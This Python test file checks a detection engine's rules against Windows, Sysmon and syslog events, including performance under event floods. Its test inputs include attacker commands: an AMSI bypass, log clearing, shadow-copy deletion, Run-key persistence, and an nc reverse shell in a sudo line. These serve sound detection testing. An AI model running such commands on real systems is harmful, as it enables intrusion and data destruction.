"""Every rule against events as the collectors write them, and under load.

The events go through forwarder.py, collector.py and syslog_listener.py, so a
change to the text one of them produces shows up here as a rule that is dead.
"""
import contextlib
import io
import time
import unittest
from datetime import datetime, timedelta
from unittest.mock import patch

import database as db
import rules
from detect_support import DetectionTestCase, forwarded, local_event, local_sysmon, process, syslog

CMD, EXPLORER = r"C:\Windows\System32\cmd.exe", r"C:\Windows\explorer.exe"


def native_forwarded(command_line, image=CMD, parent=EXPLORER):
    return forwarded("Security", 4688, SubjectUserName="bob", SubjectDomainName="LAB", NewProcessName=image,
                     CommandLine=command_line, TargetUserName="-", ParentProcessName=parent)


def native_local(command_line, image=CMD, parent=EXPLORER):
    subject = "S-1-5-21-1111111111-2222222222-3333333333-1001"
    text = (f"A new process has been created.\r\n\r\nCreator Subject:\r\n\tSecurity ID:\t\t{subject}\r\n"
            f"\tAccount Name:\t\tbob\r\n\tAccount Domain:\t\tLAB\r\n\tLogon ID:\t\t0x5E2A1\r\n\r\nTarget Subject:\r\n"
            f"\tSecurity ID:\t\tS-1-0-0\r\n\tAccount Name:\t\t-\r\n\tAccount Domain:\t\t-\r\n\tLogon ID:\t\t0x0\r\n\r\n"
            f"Process Information:\r\n\tNew Process ID:\t\t0x1a2c\r\n\tNew Process Name:\t{image}\r\n"
            f"\tCreator Process Name:\t{parent}\r\n\tProcess Command Line:\t{command_line}\r\n")
    return local_event(4688, [subject, "bob", "LAB", "0x1", "0x2", image, "%%1938", "0x3", command_line,
                              "S-1-0-0", "-", "-", "0x0", parent, "S-1-16-8192"], text)


def sysmon_local(command_line, image=CMD, parent=EXPLORER):
    return local_sysmon(1, f"Process Create:\r\nRuleName: -\r\nImage: {image}\r\nDescription: x\r\n"
                           f"CommandLine: {command_line}\r\nUser: LAB\\bob\r\nParentImage: {parent}\r\n")


OBFUSCATED = "powershell i`e`x ([char]73+[char]69) `x"
COMMANDS = {
    "rule_suspicious_process": ["mimikatz"],
    "rule_suspicious_powershell": ["powershell -enc AAAA"],
    "rule_powershell_downgrade": ["powershell -version 2"],
    "rule_powershell_obfuscation": [OBFUSCATED],
    "rule_amsi_bypass": ["powershell [Ref].Assembly.GetType('AmsiUtils')"],
    "rule_lolbin_abuse": ["mshta.exe http://x.example"],
    "rule_registry_persistence": [r"reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v x /d y"],
    "rule_indicator_removal": ["wevtutil cl Security"],
    "rule_remote_service_execution": [r"net use \\srv\admin$"],
    "rule_shadow_copy_deletion": ["vssadmin delete shadows /all"],
    "rule_unsecured_credential_search": ["findstr /si password *.txt"],
    "rule_discovery_burst": ["whoami", "systeminfo", "tasklist", "ipconfig /all"],
}


class EveryRule(DetectionTestCase):
    def fired_by(self, *events):
        hits = set()
        with patch.object(db, "record_rule_hit", lambda key, _: hits.add(key)):
            self.feed(*events)
        return hits

    def test_process_rules_with_each_collector(self):
        padding = " " + "x" * 3000  # must not push the command out of the event
        for write in (process, native_forwarded, native_local, sysmon_local):
            for rule, commands in COMMANDS.items():
                with self.subTest(collector=write.__name__, rule=rule):
                    self.assertIn(rule, self.fired_by(*[write(c + padding) for c in commands]))
            with self.subTest(collector=write.__name__, rule="process names"):
                self.assertIn("rule_masquerading", self.fired_by(write("svchost.exe", image=r"C:\Temp\svchost.exe")))
                self.assertIn("rule_suspicious_parent_child", self.fired_by(
                    write("cmd /c x", parent=r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE")))

    def test_every_other_rule(self):
        def security(event_id, **fields):
            return forwarded("Security", event_id, **fields)

        def sysmon(event_id, **fields):
            return forwarded("Sysmon", event_id, SourceImage=r"C:\t\x.exe", **fields)

        db.add_ioc("bad.example", "domain", "", "ana")
        old = (datetime.utcnow() - timedelta(hours=5)).isoformat()

        def usual_then_odd(user):
            usual = {**security(4624, TargetUserName=user, IpAddress="10.0.0.1"), "timestamp": old}
            return [usual] * 9 + [security(4624, TargetUserName=user, IpAddress="10.9.9.9")]

        siem_login = dict(source="SIEM", event_id=9001, event_type="SIEM_LoginFailed", user="admin",
                          source_ip="10.0.0.4", host="mini-siem", message="Failed login")
        cases = {
            "rule_ioc_match": [sysmon(22, Image="x", QueryName="www.bad.example")],
            "rule_brute_force": [security(4625, TargetUserName="bob", IpAddress="10.0.0.9")] * 5,
            "rule_password_spray": [security(4625, TargetUserName=f"u{i}", IpAddress="10.0.0.8") for i in range(4)],
            "rule_account_lockout": [security(4740, TargetUserName="bob")],
            "rule_new_admin_account": [security(4732, MemberSid="S-1-5-21-9", TargetUserName="Administrators")],
            "rule_log_cleared": [security(1102, SubjectUserName="bob")],
            "rule_siem_login_brute_force": [siem_login] * 5,
            "rule_lsass_access_suspicious": [sysmon(10, TargetImage=r"C:\Windows\system32\lsass.exe",
                                                    GrantedAccess="0x1010")],
            "rule_process_injection": [sysmon(8, TargetImage=EXPLORER, StartAddress="0x1")],
            "rule_dns_tunneling": [sysmon(22, Image="x", QueryName=f"{i}.example.org") for i in range(30)],
            "rule_kerberoasting": [security(4769, TargetUserName="bob@LAB", TicketEncryptionType="0x17")] * 3,
            "rule_usb_device": [security(6416, SubjectUserName="bob")],
            "rule_scheduled_task_created": [security(4698, SubjectUserName="bob", TaskName=r"\x")],
            "rule_service_installed": [forwarded("System", 7045, ServiceName="x", ImagePath=r"C:\x.exe")],
            "rule_unusual_login_hour": usual_then_odd("kim"),
            "rule_new_source_ip": usual_then_odd("lee"),
            "rule_ssh_brute_force": [syslog("sshd", "Failed password for root from 10.0.0.6 port 9 ssh2")] * 5,
            "rule_linux_privilege_escalation": [syslog("su", "(to root) bob on pts/0")],
            "rule_suspicious_sudo_command": [syslog("sudo", "bob : TTY=pts/0 ; PWD=/ ; USER=root ; "
                                                            "COMMAND=/usr/bin/nc -e /bin/sh 10.0.0.6 1")],
            "rule_linux_user_created": [syslog("useradd", "new user: name=eve, UID=1001, GID=1001, home=/, shell=/")],
            "rule_linux_user_added_to_privileged_group": [syslog("usermod", "add 'eve' to group 'sudo'")],
        }
        missing = set(rules.RULE_CATALOG) - set(cases) - set(COMMANDS) - {"rule_masquerading",
                                                                          "rule_suspicious_parent_child"}
        self.assertEqual(missing, set(), "rules without a test")
        for rule, events in cases.items():
            with self.subTest(rule=rule):
                self.assertIn(rule, self.fired_by(*events))


class UnderLoad(DetectionTestCase):
    """The rules must not get slower with every event in their time window:
    20,000 events in five minutes used to cost 100 ms for each new one."""

    def fill(self, count, event, vary=lambda i: {}):
        now = datetime.utcnow().isoformat()
        rows = [{"timestamp": now, "sender_ip": None, **event, **vary(i)} for i in range(count)]
        conn = db.get_connection()
        conn.executemany("INSERT INTO logs (timestamp, source, event_id, event_type, user, source_ip, host, message) "
                         "VALUES (:timestamp, :source, :event_id, :event_type, :user, :source_ip, :host, :message)", rows)
        conn.commit()
        conn.close()

    def cost(self, event):
        """Best of three, so another process on the machine doesn't matter."""
        entry = {"timestamp": datetime.utcnow().isoformat(), **event}
        entry["id"] = db.insert_log(entry)
        times = []
        for _ in range(3):
            start = time.perf_counter()
            with contextlib.redirect_stdout(io.StringIO()):
                rules.evaluate(dict(entry))
            times.append(time.perf_counter() - start)
        return min(times)

    def test_a_flood_does_not_slow_down_detection(self):
        failed = forwarded("Security", 4625, TargetUserName="bob", IpAddress="10.0.0.9")
        ssh = syslog("sshd", "Failed password for root from 10.0.0.9 port 9 ssh2")
        dns = forwarded("Sysmon", 22, Image="x", QueryName="a.example")
        events = (("failed logon", failed), ("ssh", ssh), ("dns", dns), ("process", process("whoami")),
                  ("group", forwarded("Security", 4732, MemberName="eve", TargetUserName="Administrators")))
        # Compared with the same machine's own speed, because a fixed limit fails on a slow one.
        quiet = {name: self.cost(event) for name, event in events}
        self.fill(10000, process("notepad"), lambda i: {"user": f"other{i}"})
        self.fill(10000, failed, lambda i: {"user": f"n{i}"})
        self.fill(10000, ssh, lambda i: {"user": f"n{i}"})
        self.fill(10000, dns)
        for name, event in events:
            with self.subTest(event=name):
                self.assertLess(self.cost(event), 8 * quiet[name])

    def test_a_flood_does_not_hide_an_attack(self):
        failed = forwarded("Security", 4625, TargetUserName="bob", IpAddress="10.0.0.9")
        ssh = syslog("sshd", "Failed password for root from 10.0.0.9 port 9 ssh2")
        self.feed(*[failed] * 4, *[ssh] * 4)
        self.fill(6000, failed, lambda i: {"user": f"bob{i}", "source_ip": f"10.1.{i // 250}.{i % 250}"})
        self.fill(6000, ssh, lambda i: {"message": "Connection closed by 10.0.0.9 port 9 [preauth]"})
        self.assertFires("Brute Force - Repeated Failed Logons (User)", {**failed, "source_ip": ""})
        self.assertFires("SSH Brute Force", ssh)


if __name__ == "__main__":
    unittest.main()
